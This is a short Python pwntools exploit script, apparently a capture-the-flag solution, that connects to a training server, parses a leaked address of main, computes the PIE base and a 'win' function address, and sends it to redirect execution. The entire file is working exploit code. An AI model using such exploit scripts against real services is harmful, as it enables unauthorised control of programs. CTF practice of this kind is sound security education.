
from pwn import *
import re

HOST = "chatelaine.cylabacademy.net"
PORT = 36769

p = remote(HOST, PORT)

data = p.recvuntil(b"Enter the address to jump to, ex => 0x12345: ")

main = int(re.search(rb"Address of main:\s*(0x[0-9a-fA-F]+)", data).group(1), 16)

main_offset = 0x134c
win_offset = 0x12aa

pie_base = main - main_offset
win_addr = pie_base + win_offset

print(f"[+] Leaked main: {hex(main)}")
print(f"[+] PIE base: {hex(pie_base)}")
print(f"[+] win address: {hex(win_addr)}")

p.sendline(hex(win_addr).encode())

print(p.recvall(timeout=5).decode(errors="replace"))
